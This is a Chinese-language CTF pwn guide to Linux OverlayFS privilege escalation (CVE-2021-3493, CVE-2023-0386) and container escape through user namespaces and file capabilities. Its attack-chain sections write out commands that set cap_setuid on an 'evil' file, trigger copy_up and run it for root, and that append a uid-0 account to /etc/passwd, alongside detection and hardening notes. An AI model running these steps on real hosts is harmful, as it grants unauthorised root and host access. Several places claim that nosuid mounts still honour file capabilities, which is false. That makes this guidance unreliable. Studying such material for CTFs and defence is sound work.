---
title: "CTF Pwn - OverlayFS 提权与文件能力"
categories: ["pwn"]
topics:
  - "overlayfs 层叠模型与 copy_up 时机"
  - "security.capability 的拷贝与命名空间换算"
  - "CVE-2021-3493 setxattr 绕过"
  - "CVE-2023-0386 copy_up 搬运能力"
  - "user namespace 与容器逃逸链"
signals:
  - "mount 输出含 overlay on / type overlay (rw,lowerdir=...)"
  - "uname -r 为 Ubuntu 4.4/4.15/5.4/5.8 系列内核"
  - "/proc/sys/kernel/unprivileged_userns_clone 读出 1"
  - "capsh --print 显示当前 userns 内拥有 cap_sys_admin"
  - "getfattr -m - 输出含 security.capability"
  - "容器内 /proc/1/root/etc/passwd 可读"
  - "内核版本低于 6.2 且存在 /dev/fuse 与 fusermount3"
  - "mountinfo 中 upperdir 路径位于可写的真实文件系统"
load_when: "目标以容器/低权用户运行且内核允许非特权 user namespace，需要判断能否用 overlayfs 的 copy_up 与文件能力完成提权或逃逸时加载本文"
---

# CTF Pwn - OverlayFS 提权与文件能力

> **适用版本**：Linux 4.4–6.8；非特权 overlay 挂载自 5.11 起（`FS_USERNS_MOUNT`）；CVE-2021-3493 影响 Ubuntu 16.04–20.10 的 4.4/4.15/5.4/5.8 内核；CVE-2023-0386 影响 6.2 之前
> **最后更新**：2026-12-13
> **覆盖**：lower/upper 合并与 copy_up、security.capability 语义、两个经典 CVE 的根因、userns 能力继承、容器逃逸与补丁判据
> **参考**：内核 `Documentation/filesystems/overlayfs.rst`、`mount(8)`、`capabilities(7)`、CVE-2021-3493 与 CVE-2023-0386 公告

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

OverlayFS 类题目分两种：一种是内核 LPE（老内核上的 CVE-2021-3493 / CVE-2023-0386），另一种是容器逃逸（能挂 overlay 但缺 host 写权限）。先判环境，再判漏洞面。

- 看到 `mount | grep overlay` 且同一行含 `lowerdir=`、`upperdir=`、`workdir=` 三个选项 → 说明当前根文件系统就是 overlay，upperdir 指向的真实路径就是"写下去会落到宿主"的位置。
- 看到 `uname -r` 落在 `4.4.0-*`/`4.15.0-*`/`5.4.0-*`/`5.8.0-*` 且带 `-generic` 后缀 → 说明是 Ubuntu 主线内核，CVE-2021-3493 的受影响面成立，优先试现成 exp。
- 看到 `uname -r` 低于 6.2 且 `/dev/fuse` 存在、`fusermount3` 有 setuid 位 → 说明可以搭出 CVE-2023-0386 需要的"userns 拥有的 superblock + 真实 fs 的 upperdir"组合。
- 看到 `/proc/sys/kernel/unprivileged_userns_clone` 为 1（或该文件不存在）且 `unshare -U true` 成功 → 说明非特权 user namespace 可用，所有 overlay 路线的前提成立。
- 看到 `capsh --print` 在 userns 内显示 `cap_sys_admin+ep` → 说明可以 `mount -t overlay`，不需要真的 root。
- 看到 `getfattr -d -m - /path` 里有 `security.capability=0sAQAA...` → 说明该文件带 file capability，其生效范围由 xattr 所属的 user namespace 决定，这是整个攻击的核心。
- 看到 `/proc/self/uid_map` 只有一行 `0 1000 1` → 说明 userns 只映射了当前 uid，跨 uid 的文件操作会被 EOVERFLOW 打回。
- 看到 `mountinfo` 中 overlay 的 `upperdir` 位于 `/var/lib/docker/overlay2/<id>/diff` 且容器内不可写 → 说明是 Docker 默认布局，逃逸需要另外的写原语，不能只靠挂 overlay。
- 看到 `dmesg` 出现 `overlayfs: missing 'upperdir'` 或 `workdir and upperdir must reside under the same mount` → 说明挂载参数顺序错，先修参数再谈利用。
- 看到内核配置 `CONFIG_USER_NS=y` 但 `kernel.unprivileged_userns_clone=0`（Debian/Ubuntu 补丁项）→ 说明 userns 被关，overlay 路线要换到"已有 CAP_SYS_ADMIN 的容器"里做。
- 看到题目只给 `CAP_SYS_ADMIN` 而没有 `CAP_DAC_OVERRIDE` → 说明能挂载但不能直接写宿主文件，走 overlay 的 copy_up 把内容"搬"进上层。
- 看到 seccomp 允许 `mount` 但拒绝 `unshare` → 说明只能用已有的 mount namespace，检查 `/proc/self/mountinfo` 里是否存在可写的 upperdir。

决策路径：

- 内核 5.11 之前 + Ubuntu 内核 + userns 可用 → 先打 CVE-2021-3493，成功率最高、利用链最短。
- 内核 6.2 之前 + 有 `/dev/fuse` → 打 CVE-2023-0386，需要 FUSE 才能造出"带 capability 的 lower"。
- 内核已打补丁但容器有 `CAP_SYS_ADMIN` → 走容器逃逸：overlay 覆盖 `/etc/passwd`、`/etc/cron.d`、`/root/.ssh/authorized_keys` 等宿主可见路径。
- 无 userns、无 CAP_SYS_ADMIN、无 setuid → 放弃 overlay 路线，转 `cgroup release_agent` 或内核堆漏洞。
- 能写 upperdir 但挂载被 `nosuid` 限制 → 改打 file capability（`security.capability`）而不是 setuid 位，`nosuid` 不影响 capability。
- 目标有 `fs.protected_hardlinks=1`/`protected_symlinks=1` → 先读 sysctl 值，被保护时改走 overlay 的 `redirect_dir`/`metacopy` 特性。

按序补测清单（命中即止）：

```bash
uname -r; grep -E 'user_namespace|overlay' /proc/filesystems
mount | grep -E 'overlay|upperdir'
cat /proc/sys/kernel/unprivileged_userns_clone 2>/dev/null
unshare -Ur true && echo userns-ok
capsh --print | sed -n '1,6p'
ls -l /dev/fuse /usr/bin/fusermount3 2>/dev/null
```

## 核心知识点

### 层叠模型：lower、upper 与 work

- overlayfs 把多个 lower 目录与一个 upper 目录合成一个视图；`lowerdir=` 支持冒号分隔的多层，最左优先，`upperdir=` 只允许一个。
- `workdir=` 必须与 `upperdir` 在同一个文件系统、同一个 mount 内，内核用它做原子 rename 的中转，否则挂载直接 `EINVAL`。
- 读路径优先 upper，未命中再逐层查 lower；写路径必须先 copy_up，把 lower 的 inode 内容整体复制到 upper，再在 upper 上完成写。
- copy_up 的触发点：`open(O_WRONLY/O_RDWR)`、`truncate`、`chmod`、`chown`、`setxattr`、`link`、`rename`（开 `redirect_dir` 时）、`utimes`。
- 只读打开不会 copy_up；`open(O_RDONLY)` 后 `mmap(PROT_WRITE)` 会因 `VM_MAYWRITE` 触发 copy_up，这是常被忽略的触发面。
- `metacopy=on` 时只把元数据复制到 upper，数据仍读 lower，会产生"upper 有 inode 但 data 指向 lower"的状态，是绕过文件内容校验的一条路。
- `index=on` 时 overlay 用 `trusted.overlay.origin`（非特权用 `user.overlay.origin`）记录 lower 身份，防止 hardlink 断裂；`userxattr` 选项让非特权挂载可用 `user.overlay.*` 命名空间。
- 非特权挂载自 5.11 起支持：`unshare -Urm` 后在 userns 内 `mount -t overlay`，前提是内核 `CONFIG_USER_NS=y` 且 overlayfs 带 `FS_USERNS_MOUNT`。
- `nosuid` 是挂载属性：若 lower 或 upper 所在 mount 带 `nosuid`，合并视图里的 setuid 位被忽略，但 `security.capability` 仍然生效。
- overlay 的 inode 是合成的 `ovl_inode`，`st_ino` 与底层不一致；用 `stat` 对比 upper/lower 的 inode 号可判断某文件是否已 copy_up。
- 挂载信息在 `/proc/self/mountinfo` 的 `- overlay overlay rw,lowerdir=...` 段，`findmnt -t overlay -o TARGET,OPTIONS` 更易读。

```bash
# 在 userns 内挂一个最小 overlay（unshare -r 把当前用户映射成 root）
unshare -Urm sh -c '
mkdir -p /tmp/ovl/{l,u,w,m}
echo lower-data > /tmp/ovl/l/a.txt
mount -t overlay overlay \
  -o lowerdir=/tmp/ovl/l,upperdir=/tmp/ovl/u,workdir=/tmp/ovl/w /tmp/ovl/m
cat /tmp/ovl/m/a.txt
echo x >> /tmp/ovl/m/a.txt      # 触发 copy_up
ls -l /tmp/ovl/u/               # upper 里出现 a.txt
'
```

### copy_up 与 xattr：能力泄漏的根因

- copy_up 不只复制数据，还复制 xattr；`ovl_copy_xattr()` 遍历 lower inode 的 xattr 列表，逐个 `vfs_getxattr` 再 `__vfs_setxattr` 写到 upper。
- 问题就出在这里：`__vfs_setxattr` 是内核内部接口，跳过了 `vfs_setxattr` 上的 `cap_convert_nscap()` 与权限检查，`security.capability` 被原样搬过去。
- `security.capability` 的语义由"文件所在文件系统的 user namespace"解释：同一个 xattr，在 userns 里表示"对本 ns 有效的能力"，在 init ns 里就表示"对宿主有效的能力"。
- xattr 二进制格式：`struct vfs_cap_data`，magic 为 `VFS_CAP_REVISION_2`（0x02000000）时含 permitted/inheritable 各两组 u32，`VFS_CAP_FLAGS_EFFECTIVE`（0x000001）表示 permitted 立即生效。
- 因此"在 userns 里给自己文件设 cap"本身合法（有本 ns 的 `CAP_SETFCAP` 即可），非法的是 copy_up 把它搬进 init ns 的 upper 文件。
- `cap_convert_nscap()` 的作用就是把 xattr 在 userns 与 init ns 之间换算；copy_up 路径绕过它，等于把"ns 内特权"洗成"宿主特权"。
- 同理，`trusted.overlay.*` 与 `user.overlay.*` 元数据也在 copy_up 时被搬运，攻击面不止 capability 一种。
- 判据：copy_up 之后对 upper 文件执行 `getcap`，若显示 `cap_setuid+ep` 而该文件在宿主上属于普通用户，即为泄漏成功。

```bash
# 观察 copy_up 前后的 xattr 变化（需要 attr 与 libcap 工具）
getfattr -d -m - /tmp/ovl/l/a.txt          # lower 侧
echo trigger >> /tmp/ovl/m/a.txt           # 触发 copy_up
getfattr -d -m - /tmp/ovl/u/a.txt          # upper 侧，看 security.capability 是否出现
getcap /tmp/ovl/u/a.txt
```

### CVE-2021-3493：setxattr 绕过

- 这是 Ubuntu 特有的补丁引入的缺陷：Ubuntu 在 overlayfs 的 `ovl_setxattr` 路径上放宽了检查，允许 userns 内的用户对自己拥有的文件设置 `security.capability`。
- 正常上游逻辑要求调用者在"文件所在文件系统的 user namespace"里拥有 `CAP_SETFCAP`；Ubuntu 的改动把判定替换成了更宽松的条件，导致 userns 内的 `setxattr` 能穿透到真实文件系统。
- 攻击模型：`unshare(CLONE_NEWUSER|CLONE_NEWNS)` → 挂 overlay（lower 与 upper 都在可写目录）→ 对合并视图里的文件 `setxattr("security.capability", cap_setuid+ep)` → upper 的底层文件被写入 capability → 在宿主命名空间执行该文件，`setuid(0)` 成功。
- 受影响版本：Ubuntu 16.04 的 4.4、18.04 的 4.15、20.04 的 5.4、20.10 的 5.8；官方在 2021-04 的内核更新中收紧检查。
- 判据：`uname -r` 的 ABI 号低于修复版本；`getcap` 在宿主路径上能看到 userns 里设置的 cap。
- 与 CVE-2023-0386 的差异：3493 是"直接写 xattr"，0386 是"copy_up 搬运 xattr"；前者不依赖 FUSE，后者必须能造出带 cap 的 lower。
- 修复后的行为：`setxattr` 返回 `EPERM`，不再静默成功，因此可以直接用返回值探测是否已修复。

### CVE-2023-0386：copy_up 搬运 file capability

- 根因：`ovl_copy_up_one()` 在内核上下文里把 lower 的 `security.capability` 复制到 upper，没有按 `cap_convert_nscap()` 做命名空间换算，也没有检查 upper 所在 superblock 的 userns。
- 利用必须解决"如何在 lower 放一个带 cap 的文件"：普通文件系统属于 init userns，userns 内的 root 没有 `CAP_SETFCAP`，所以要用 FUSE —— FUSE 的 superblock 由挂载者的 userns 拥有，在其上设 cap 是合法的。
- 攻击模型：`unshare(CLONE_NEWUSER|CLONE_NEWNS)` → `fusermount3` 挂一个自实现的 FUSE 目录（返回带 `security.capability` 的文件）→ 以该 FUSE 目录为 lower、以真实文件系统目录为 upper 挂 overlay → 打开文件触发 copy_up → upper 上出现一个属于 init ns、带 `cap_setuid+ep` 的文件 → 执行它。
- 关键点：upper 文件的所有者仍是映射后的 uid（普通用户），但 capability 按 init ns 解释，`setuid(0)` 会成功，因为 `cap_setuid` 在 effective 集里。
- 修复 commit 在 6.2 落地（`ovl: fail on invalid ... copy up`），判断方式：`uname -r` ≥ 6.2 或发行版 backport 了该补丁。
- FUSE 不是唯一路径：任何"superblock 属于本 userns 且支持 xattr"的文件系统都能当 lower，例如在 userns 里再挂一层 overlay 或 tmpfs（tmpfs 是否支持 `security.capability` 取决于 `CONFIG_TMPFS_XATTR` 与挂载者 ns）。
- 判据：`getcap` 在宿主路径上读到 cap、且 `stat` 显示属主是普通 uid，两者同时成立说明搬运算术成功而不是本来就有 cap。

### user namespace 与 capability 继承链

- `unshare(CLONE_NEWUSER)` 之后进程在 ns 内有全套 capability，但这些 capability 只对"本 ns 拥有的资源"生效，`capable(CAP_SYS_ADMIN)` 在 init ns 视角下仍是 0。
- 映射规则在 `/proc/<pid>/uid_map`：`0 1000 1` 表示 ns 内的 0 映射到宿主的 1000；写映射要么一次写全，要么用 `newuidmap`/`newgidmap` 配合 subuid 配置。
- `capable()` 与 `ns_capable()` 的区别决定了很多判断：文件 capability 的检查用 `file_ns_capable()`，它比对的是"打开文件时所在的 userns"。
- `execve` 的 capability 计算顺序：先按 setuid 位提升，再叠加 file capability 的 permitted/inheritable，最后受 `securebits` 与 `no_new_privs` 裁剪。
- `PR_SET_NO_NEW_PRIVS=1` 会让 setuid 与 file capability 全部失效；容器默认常带这个标志，先读 `/proc/self/status` 的 `NoNewPrivs`。
- `nosuid` 只屏蔽 setuid/setgid 位，不屏蔽 `security.capability`；这是"setuid 被挡但 cap 仍可用"的常见误判来源。
- 从 userns 逃到 init ns 的合法路径很少：`setns()` 到 init userns 需要 `CAP_SYS_ADMIN` in init ns，所以攻击目标通常是"让 init ns 的某个进程执行我们的代码"。
- 常见落点：`/etc/passwd`（加 uid=0 用户）、`/etc/cron.d/*`（root 周期执行）、`/root/.ssh/authorized_keys`、`/etc/ld.so.preload`、`/lib/systemd/system/*.service`。

| 场景 | 判据 | 动作 |
| --- | --- | --- |
| Ubuntu 老内核 | `uname -r` 命中 4.4/4.15/5.4/5.8 | 直接打 CVE-2021-3493 |
| 6.2 之前有 FUSE | `/dev/fuse` 存在、fusermount3 带 suid | 打 CVE-2023-0386 |
| 容器内可挂载 | userns 内 `cap_sys_admin` 有效 | 挂 overlay 覆盖宿主可见文件 |
| 只有只读 rootfs | mountinfo 中 upperdir 不可写 | 改走 `/proc/1/root` 或 cgroup |
| 目标带 NoNewPrivs | `/proc/self/status` 的 `NoNewPrivs: 1` | setuid/cap 全部失效，换内核漏洞 |

### 补丁判据与检测

- 3493 的补丁改变了 `ovl_setxattr` 的权限判定，修复后 userns 内对合并视图 `setxattr` 会返回 `EPERM`，可直接作为探测信号。
- 0386 的补丁在 copy_up 时校验 capability xattr 的来源 ns，修复后 `getcap` 在 upper 上读不到 cap，或 copy_up 返回 `EPERM`。
- 发行版 backport 会让 `uname -r` 不可靠：Ubuntu 常在 ABI 号上做递增（如 `5.4.0-105-generic`），要查 `apt changelog linux-image-$(uname -r)` 或 `/usr/share/doc/linux-image-*/changelog.Debian.gz`。
- 检测特征：短时间内大量 `unshare(CLONE_NEWUSER)`、`mount("overlay")`、对同一路径反复 `setxattr("security.capability")`，在审计日志里是明显指纹。
- 加固项：`kernel.unprivileged_userns_clone=0`、`user.max_user_namespaces=0`、`fs.protected_*`、AppArmor 限制 `mount` 与 `pivot_root`。
- Docker 侧：`--security-opt no-new-privileges`、去掉 `CAP_SYS_ADMIN`、`--read-only`，都能直接掐断本文的路线。

## 攻击链与解题流程

### Step 1 判定内核与挂载面

**目的**：确定是"打内核 CVE"还是"做容器内逃逸"，并确认 userns 是否可用。

**命令**：

```bash
uname -r; cat /etc/os-release | head -3
grep -E '^CONFIG_(USER_NS|OVERLAY_FS|FUSE_FS|TMPFS_XATTR)=' /boot/config-$(uname -r) 2>/dev/null
cat /proc/sys/kernel/unprivileged_userns_clone 2>/dev/null
grep -E 'overlay' /proc/self/mountinfo | head -3
```

**失败分支**：`/boot/config-*` 缺失时读 `/proc/config.gz`；`unprivileged_userns_clone` 文件不存在说明是上游内核（默认允许），直接 `unshare -Ur true` 实测；mountinfo 里没有 overlay 说明根文件系统不是 overlay，改看 `/proc/1/mountinfo`。

### Step 2 建立 user namespace 与 mount namespace

**目的**：拿到一个能挂 overlay 的命名空间，同时保持对宿主文件系统的可见性。

**命令**：

```bash
unshare -Urm --propagation private sh -c '
  id; cat /proc/self/uid_map
  capsh --print | head -4
  mount -t tmpfs none /tmp 2>/dev/null || true
'
```

**失败分支**：`unshare: unshare failed: Operation not permitted` 说明 userns 被禁或 seccomp 拦了 `unshare`，改用已有容器里的 `CAP_SYS_ADMIN`；`write /proc/self/uid_map: Operation not permitted` 说明映射写晚了，必须在 `unshare` 后立刻写且只能写一次。

### Step 3 构造带 capability 的 lower

**目的**：让 lower 里存在一个 `security.capability` xattr 按本 userns 解释的文件。

**命令**：

```bash
# 路线 A：直接设置（仅当 lower 所在 superblock 属于本 userns）
setcap cap_setuid+ep /tmp/ovl/l/evil
getcap /tmp/ovl/l/evil

# 路线 B：FUSE 提供 lower（superblock 属于本 userns）
fusermount3 -o allow_other /tmp/fuse
# 由自实现的 FUSE 进程对 getxattr 返回 security.capability
```

**失败分支**：`setcap` 返回 `Operation not permitted` 说明 superblock 属于 init ns，必须换 FUSE 路线；FUSE 挂载失败时检查 `/dev/fuse` 权限与 `fusermount3` 的 setuid 位，或者用 `unshare -Ur` 后再挂。

### Step 4 触发 copy_up 并确认能力搬运

**目的**：让 upper 上出现一个带能力的文件，并验证它按 init ns 解释。

**命令**：

```bash
mount -t overlay overlay \
  -o lowerdir=/tmp/fuse,upperdir=/tmp/up,workdir=/tmp/work /tmp/merged
echo x >> /tmp/merged/evil          # 触发 copy_up
getfattr -d -m - /tmp/up/evil | grep capability
getcap /tmp/up/evil
```

**失败分支**：upper 上没有该文件说明没触发 copy_up（只读打开不算），改用 `chmod`/`setxattr` 强制触发；有文件但 `getcap` 为空说明内核已修（或 `CONFIG_SECURITY` 未开），回到 Step 1 重判版本。

### Step 5 执行并完成提权或逃逸

**目的**：用搬运后的 cap 文件拿到 uid 0，或把内容落到宿主可见路径完成逃逸。

**命令**：

```bash
# 提权：文件带 cap_setuid+ep 时，程序内 setuid(0) 即可
cp /tmp/up/evil /tmp/evil && chmod +x /tmp/evil && /tmp/evil
id

# 逃逸：把 payload 写进宿主可见路径（需 upperdir 在宿主上）
echo 'root2:x:0:0:root:/root:/bin/sh' >> /etc/passwd
```

**失败分支**：`setuid(0)` 返回 `EPERM` 说明 capability 未生效（多半是 `no_new_privs` 或 `nosuid` 之外的 LSM 拦截），改查 `NoNewPrivs` 与 AppArmor 配置；写 `/etc/passwd` 失败说明 upperdir 不在宿主路径上，改走 `/proc/1/root` 写同一文件。

## 常见变体与绕过

- **CVE-2021-3493 直接 setxattr**：不依赖 FUSE，直接给合并视图里的文件设 cap；判据是宿主路径上 `getcap` 立刻能读到 `cap_setuid+ep`。
- **CVE-2023-0386 FUSE + copy_up**：FUSE 提供带 cap 的 lower，copy_up 搬到真实 upper；判据是 `stat` 属主为普通 uid 而 `getcap` 有 cap。
- **metacopy 数据分离**：`metacopy=on` 时只搬元数据，upper 文件内容仍读 lower，可绕过按内容做校验的防护；判据是 `du` 显示 upper 文件大小为 0 但读得到内容。
- **redirect_dir 重定向**：`redirect_dir=on` 允许 rename 只改元数据，构造指向宿主路径的重定向；判据是 `trusted.overlay.redirect`/`user.overlay.redirect` xattr 出现。
- **index=on 的 hardlink 复用**：用 `trusted.overlay.origin` 把同一 inode 挂到不同路径，绕过"文件已存在"检查；判据是 `stat` 的 inode 号相同而路径不同。
- **nosuid 下的 capability 路线**：被 `nosuid` 挡掉 setuid 时改用 `security.capability`；判据是 setuid 程序无效但 `getcap` 文件可执行成功。
- **/proc/1/root 直写**：不挂 overlay，直接用 `/proc/1/root` 写宿主文件；判据是 `ls /proc/1/root/etc/passwd` 可读且写入返回 0。
- **cgroup release_agent 兜底**：overlay 被禁时用 cgroup v1 的 release_agent 执行 root 命令；判据是 `/sys/fs/cgroup/*/release_agent` 可写。
- **copy_up 竞态**：两个进程同时打开同一文件触发 copy_up，利用中间态拿到半初始化文件；判据是 `ls -l` 期间文件大小在两个值之间抖动。
- **workdir 复用**：把 workdir 指到可写的宿主目录，让内核在 copy_up 的 rename 阶段把内容落到宿主；判据是 workdir 下出现 `work/incompat` 与临时文件。

## 工具与脚本模板

| 工具 | 用途与关键参数 |
| --- | --- |
| `unshare -Urm --propagation private` | 一键建 userns+mountns 并把当前用户映射成 root |
| `newuidmap`/`newgidmap` | 写多行 uid_map，构造多 uid 映射 |
| `mount -t overlay -o lowerdir=,upperdir=,workdir=` | 挂载叠加视图，注意三项顺序与同 fs 约束 |
| `setcap cap_setuid+ep file` | 设置 file capability，验证 superblock 是否属于本 ns |
| `getcap -r /` | 批量枚举带 capability 的文件，找可利用落点 |
| `getfattr -d -m -` | 直接读 xattr 原文，确认 `security.capability` 的十六进制内容 |
| `capsh --print` | 打印当前 capability 集合与 securebits |
| `findmnt -t overlay -o TARGET,OPTIONS` | 快速读 overlay 的挂载选项 |
| `fusermount3 -o allow_other` | 非特权挂 FUSE，为 0386 造 lower |
| `strace -f -e trace=mount,setxattr,unshare` | 观察 exp 的调用顺序，定位失败点 |
| `bpftrace` | 跟踪 `ovl_copy_up_one` 与 `vfs_setxattr`，确认是否走到搬运 |
| `docker inspect`/`podman inspect` | 读容器的 `SecurityOpt`、`CapAdd`、`MaskedPaths` |

最小可复制脚本（依赖 bash、util-linux、attr、libcap）：

```bash
#!/bin/bash
# 判定 overlay 路线并做一次无害的能力搬运自测
set -u
root=$(mktemp -d /tmp/ovltest.XXXXXX)
mkdir -p "$root"/{l,u,w,m}
echo data > "$root/l/f"

unshare -Urm --propagation private bash -c "
  mount -t overlay overlay -o lowerdir=$root/l,upperdir=$root/u,workdir=$root/w $root/m || exit 11
  if setcap cap_setuid+ep $root/l/f 2>/dev/null; then echo 'MODE=direct-setxattr'; else echo 'MODE=need-fuse'; fi
  echo trigger >> $root/m/f || exit 12
  getfattr -d -m - $root/u/f 2>/dev/null | grep -q security.capability \
    && echo 'COPYUP_CAP=leaked' || echo 'COPYUP_CAP=blocked'
" || echo "STAGE=failed rc=$?"
rm -rf "$root"
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| `mount -t overlay` 报 `Invalid argument` | `workdir` 与 `upperdir` 不在同一文件系统 | 把两者放到同一分区，且 workdir 必须为空目录 |
| `setcap` 返回 `Operation not permitted` | lower 的 superblock 属于 init userns | 改用 FUSE 造 lower，或先在本 userns 内挂 tmpfs |
| copy_up 后 upper 文件没有 cap | 内核已打 0386 补丁 | 查 `dmesg` 与发行版 changelog，换 3493 或放弃 |
| `getcap` 有 cap 但执行仍失败 | `NoNewPrivs=1` 或 `nosuid` 叠加 | 读 `/proc/self/status`，必要时换非 setuid 的落点 |
| 写 `/etc/passwd` 成功但无法登录 | 写的是合并视图，没落到宿主 upper | 用 `findmnt` 确认 upperdir 的真实路径，直接写宿主路径 |
| `unshare` 成功但 `mount` 失败 | 缺 `CAP_SYS_ADMIN` in userns 或 seccomp 拦 mount | `capsh --print` 核对，换容器内已有权限的场景 |
| 提权后 `id` 显示 uid 仍是原值 | 只改了 euid，`setuid(0)` 未调用 | 在 payload 里显式 `setresuid(0,0,0)` |
| 版本号判断错误 | 发行版 backport 了补丁但版本号没变 | 以 `setxattr`/copy_up 的实测返回值为准 |

验证判据（可证伪）：

- 验证：`getcap /tmp/up/evil` 输出 `cap_setuid+ep`，且 `stat -c %u` 显示属主为普通 uid，两者同时成立才算搬运成功。
- 验证：执行 payload 后 `id` 的 uid、euid、suid 全为 0，仅 euid 为 0 只算半提权。
- 验证：`findmnt -t overlay -o TARGET,OPTIONS` 中 upperdir 路径可从宿主访问，才可能构成逃逸；否则只是本 ns 内的假象。
- 验证：修复版内核上同一条命令返回 `EPERM`（setxattr）或 copy_up 后 `getcap` 为空，说明补丁确实生效。
- 验证：`dmesg` 无 `overlayfs: ...` 告警，说明挂载参数与 copy_up 路径正常，排除了参数错误导致的假成功。

## 进阶方向

- 在 5.11–6.1 的多个发行版内核上重测 0386，量化 backport 差异：同一 `uname -r` 下 `getcap` 结果可能不同。
- 用自写 FUSE 返回畸形 `security.capability`（rev3、超长、重复 key），观察 `ovl_copy_xattr` 的边界处理是否还有第二类缺陷。
- 研究 `metacopy=on` 下"upper 无数据但可执行"的状态是否能绕过基于文件哈希的完整性校验。
- 把 overlay 路线与 cgroup v2 的 `notify_on_release` 组合，比较两条在容器逃逸中的稳定性与可检测性。
- 在开启 AppArmor 的 Ubuntu 上验证：哪些 profile 会拦住 `mount("overlay")`，给出可落地的检测规则。
- 用 `bpftrace` 统计生产环境中 `ovl_copy_up_one` 的调用频次与调用者 uid，评估该攻击面的可观测性。
- 验证 tmpfs 在 userns 内是否支持 `security.capability`，若不支持，给出替代的 lower 构造清单。

## 参考来源

- 内核 OverlayFS 文档（lower/upper/workdir、copy_up、metacopy、index）：<https://docs.kernel.org/filesystems/overlayfs.html>（访问于 2026-12-13）
- `mount(8)` 手册页（overlay 选项与 workdir 约束）：<https://man7.org/linux/man-pages/man8/mount.8.html>（访问于 2026-12-13）
- `capabilities(7)` 手册页（file capability 与 securebits）：<https://man7.org/linux/man-pages/man7/capabilities.7.html>（访问于 2026-12-13）
- `user_namespaces(7)` 手册页（uid_map 与 ns 内能力）：<https://man7.org/linux/man-pages/man7/user_namespaces.7.html>（访问于 2026-12-13）
- `xattr(7)` 手册页（`security.*` 命名空间与权限）：<https://man7.org/linux/man-pages/man7/xattr.7.html>（访问于 2026-12-13）
- CVE-2021-3493 详情（Ubuntu overlayfs setxattr）：<https://nvd.nist.gov/vuln/detail/CVE-2021-3493>（访问于 2026-12-13）
- CVE-2023-0386 详情（overlayfs copy_up 能力搬运）：<https://nvd.nist.gov/vuln/detail/CVE-2023-0386>（访问于 2026-12-13）
- 内核 overlayfs 源码目录（`ovl_copy_xattr` 与 `ovl_copy_up_one`）：<https://elixir.bootlin.com/linux/latest/source/fs/overlayfs>（访问于 2026-12-13）
- `setcap(8)` 手册页（file capability 的设置与 xattr 关系）：<https://man7.org/linux/man-pages/man8/setcap.8.html>（访问于 2026-12-13）
